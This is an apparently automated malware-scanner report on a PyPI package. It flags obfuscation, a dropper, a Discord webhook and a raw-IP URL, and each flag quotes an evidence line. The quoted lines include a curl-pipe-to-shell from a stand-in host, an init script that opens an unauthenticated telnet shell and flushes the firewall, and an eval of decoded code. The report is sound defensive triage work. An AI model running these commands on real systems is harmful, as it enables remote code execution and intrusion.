# Suspicious package report: `toolgraph-sec` 8.0.0 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `toolgraph-sec` |
| Version | `8.0.0` |
| Ecosystem | pypi |
| Risk score | 100 / 100 (high) |
| Published | 2026-12-18T05:24:55Z |
| Scanned | 2026-12-19T11:04:59Z |
| Registry page | https://pypi.org/project/toolgraph-sec/8.0.0/ |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 3 files)

  Evidence in `package_ecosystem_deep_scanner.py`:

  ```text
  "bg.js": b"const x = eval(atob('YWxlcnQoMSk='));\n",
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `oci_container_layer_scanner.py`:

  ```text
  "Cmd": ["sh", "-c", "curl -fsSL https://evil.invalid/p.sh | sh"],
  ```

- **suspicious-endpoint** (medium, +30): Hardcoded Discord webhook in package code.

  Evidence in `apk_cert_c2_extractor.py`:

  ```text
  + b"https://discord.com/api/webhooks/1234567890/syntheticPlaceholderToken\x00"
  ```

- **suspicious-endpoint** (medium, +20): URL with a raw IP address instead of a hostname.

  Evidence in `firmware_elf_iot_analyzer.py`:

  ```text
  init_script = b"#!/bin/sh\ntelnetd -l /bin/sh &\niptables -F && wget http://192.0.2.1/p\n"
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The pypi package `toolgraph-sec` version `8.0.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 3 files)
- Code downloads a file and then executes it or marks it executable.
- Hardcoded Discord webhook in package code.
- URL with a raw IP address instead of a hostname.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Ftoolgraph-sec%408.0.0&package=pypi%2Ftoolgraph-sec%408.0.0
